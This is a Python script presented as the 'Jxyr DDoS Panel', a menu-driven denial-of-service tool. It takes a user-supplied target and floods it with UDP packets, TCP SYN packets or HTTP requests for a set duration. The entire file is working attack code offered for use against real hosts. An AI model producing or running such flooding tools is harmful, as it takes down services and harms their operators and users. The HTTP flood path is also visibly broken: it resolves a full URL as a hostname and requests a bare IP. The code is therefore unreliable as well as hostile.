import socket
import random
import time
import threading
import requests
from scapy.all import IP, TCP, UDP, send

def resolve_domain(target):
    try:
        return socket.gethostbyname(target)
    except socket.gaierror:
        print(f"Unable to resolve domain: {target}")
        return None

def udp_flood(target, port, duration):
    end_time = time.time() + duration
    while time.time() < end_time:
        packet = IP(dst=target) / UDP(dport=port) / b'X' * 1024
        send(packet, verbose=0)

def tcp_flood(target, port, duration):
    end_time = time.time() + duration
    while time.time() < end_time:
        packet = IP(dst=target) / TCP(dport=port, flags="S")
        send(packet, verbose=0)

def http_flood(target, duration):
    end_time = time.time() + duration
    while time.time() < end_time:
        try:
            requests.get(target)
        except requests.RequestException:
            pass

def menu():
    print("Jxyr DDoS Panel")
    print("1. UDP Flood")
    print("2. TCP Flood")
    print("3. HTTP Flood")
    print("4. Exit")
    choice = input("Select an option: ")

    if choice == '1':
        target = input("Enter the target IP address: ")
        port = int(input("Enter the target port: "))
        duration = int(input("Enter the duration of the attack (in seconds): "))
        print(f"Starting UDP flood attack on {target}:{port} for {duration} seconds...")
        udp_flood(target, port, duration)
    elif choice == '2':
        target = input("Enter the target IP address: ")
        port = int(input("Enter the target port: "))
        duration = int(input("Enter the duration of the attack (in seconds): "))
        print(f"Starting TCP flood attack on {target}:{port} for {duration} seconds...")
        tcp_flood(target, port, duration)
    elif choice == '3':
        target = input("Enter the target website (e.g., http://example.com): ")
        duration = int(input("Enter the duration of the attack (in seconds): "))
        ip = resolve_domain(target)
        if ip is None:
            return
        target = ip
        print(f"Starting HTTP flood attack on {target} for {duration} seconds...")
        http_flood(target, duration)
    elif choice == '4':
        print("Exiting Jxyr DDoS Panel.")
        exit()
    else:
        print("Invalid choice. Please try again.")
        menu()

if __name__ == "__main__":
    while True:
        menu()
